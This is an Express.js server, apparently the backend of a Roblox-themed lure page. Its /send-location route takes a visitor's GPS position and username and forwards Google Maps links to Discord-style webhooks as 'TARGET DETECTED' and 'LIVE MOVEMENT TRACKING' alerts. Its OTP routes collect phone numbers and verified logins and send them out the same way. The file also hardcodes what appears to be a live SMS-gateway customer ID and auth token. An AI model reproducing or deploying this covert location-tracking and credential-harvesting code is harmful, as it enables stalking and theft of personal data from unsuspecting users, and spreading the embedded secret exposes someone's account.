const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; 

// 🔥 CREDENTIALS 🔥
const MC_CUSTOMER_ID = "C-CA09D675E3E646A";
const MC_AUTH_TOKEN = "eyJhbGciOiJIUzUxMiJ9.eyJzdWIiOiJDLUNBMDlENjc1RTNFNjQ2QSIsImlhdCI6MTc2ODAwMDU3MiwiZXhwIjoxOTI1NjgwNTcyfQ.qCkD_BupnrzafFYviGz-wPMNufY5KCTxoMgOEVPRFHyfXJnjxCUl2Z04YHM0Jx9bsVJb1zHoD9mbt7uhNq1JCQ";

// --- DUAL WEBHOOK HELPER ---
async function sendWebhook(title, color, fields, accuracy = 100) {
  const embed = {
    title: title, color: color, fields: fields, 
    footer: { text: "Aditi Live Tracker" }, timestamp: new Date()
  };

  // 1. PRIMARY WEBHOOK (Hamesha bhejega - General Info)
  // Sirf tab bhejenge jab accuracy kharab ho ya initial ho, taaki spam na ho main webhook pe
  if (process.env.WEBHOOK_URL && accuracy > 15) {
      try {
        await fetch(process.env.WEBHOOK_URL, {
          method: "POST", headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ embeds: [embed] })
        });
      } catch (err) { console.error("Main Webhook Error"); }
  }

  // 2. SECONDARY WEBHOOK (SPAM CHANNEL - High Accuracy Only)
  // Render me 'WEBHOOK_URL_2' zaroor add karna
  if (process.env.WEBHOOK_URL_2 && accuracy <= 15) {
      const liveEmbed = { ...embed, title: "🔴 LIVE TRACKING STREAM (<15m)", color: 3066993 }; // Green
      try {
        await fetch(process.env.WEBHOOK_URL_2, {
          method: "POST", headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ embeds: [liveEmbed] })
        });
        console.log("Live Stream Hit -> Webhook 2");
      } catch (err) { console.error("Webhook 2 Error"); }
  }
}

app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName, accuracy, type } = req.body;
  const mapLink = `https://www.google.com/maps?q=${lat},${lon}`;
  
  let statusTitle = "📍 TARGET DETECTED";
  let color = 16776960; // Yellow

  if(type === "LIVE_STREAM") {
      statusTitle = "📡 LIVE MOVEMENT TRACKING";
      color = 3447003; // Blue
  } else if(type === "FINAL_REPORT") {
      statusTitle = "🏁 SESSION ENDED";
      color = 15158332; // Red
  }

  await sendWebhook(statusTitle, color, [
    { name: "👤 Identity", value: `**User:** ${username}`, inline: true },
    { name: "📡 Data", value: `**Acc:** ${Math.round(accuracy)}m\n**Status:** ${type}`, inline: true },
    { name: "🌍 Location", value: `[Open Map](${mapLink})`, inline: false }
  ], accuracy);

  res.sendStatus(200);
});

// ... (Baaki OTP aur User Info routes same rahenge pichle code jaise) ...
// --- ROBLOX INFO ROUTE ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  try {
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ usernames: [username], excludeBannedUsers: true }) });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    const userId = idData.data[0].id;
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();
    res.json({ found: true, username: userData.name, displayName: userData.displayName, id: userId, created: userData.created, avatarHead: headData.data[0]?.imageUrl });
  } catch (e) { res.json({ found: false }); }
});

app.post("/send-otp", async (req, res) => {
  const { mobile, username, displayName } = req.body;
  try {
      const sendUrl = `https://cpaas.messagecentral.com/verification/v3/send?countryCode=91&customerId=${MC_CUSTOMER_ID}&flowType=SMS&mobileNumber=${mobile}`;
      const smsResp = await fetch(sendUrl, { method: "POST", headers: { "authToken": MC_AUTH_TOKEN } });
      const smsData = await smsResp.json();
      if(smsData.responseCode === 200) {
          sessions[mobile] = { verificationId: smsData.data.verificationId, username, displayName };
          await sendWebhook("📱 OTP SENT", 16776960, [{ name: "User", value: username, inline: true }, { name: "Mobile", value: `+91 ${mobile}`, inline: true }], 100);
          res.json({ success: true });
      } else { res.status(400).json({ success: false, message: "Gateway Error" }); }
  } catch (e) { res.status(500).json({ success: false, message: "Server Error" }); }
});

app.post("/verify-otp", async (req, res) => {
  const { mobile, otp } = req.body;
  const session = sessions[mobile];
  if (!session) return res.status(400).json({ success: false, message: "Expired" });
  if (session.verificationId) {
      try {
          const verifyUrl = `https://cpaas.messagecentral.com/verification/v3/validateOtp?countryCode=91&mobileNumber=${mobile}&verificationId=${session.verificationId}&customerId=${MC_CUSTOMER_ID}&code=${otp}`;
          const verifyResp = await fetch(verifyUrl, { method: "GET", headers: { "authToken": MC_AUTH_TOKEN, "Content-Type": "application/json" } });
          const verifyData = await verifyResp.json();
          if (verifyData.responseCode === 200 && (verifyData.data?.verificationStatus === "VERIFIED" || verifyData.data?.verificationStatus === "VERIFICATION_COMPLETED")) {
               await sendWebhook("✅ LOGIN SUCCESS", 3066993, [{ name: "User", value: session.username, inline: true }, { name: "Mobile", value: mobile, inline: true }], 100);
               if(sessions[mobile]) delete sessions[mobile];
               return res.json({ success: true });
          }
      } catch (e) {}
  }
  res.status(400).json({ success: false, message: "Invalid OTP" });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
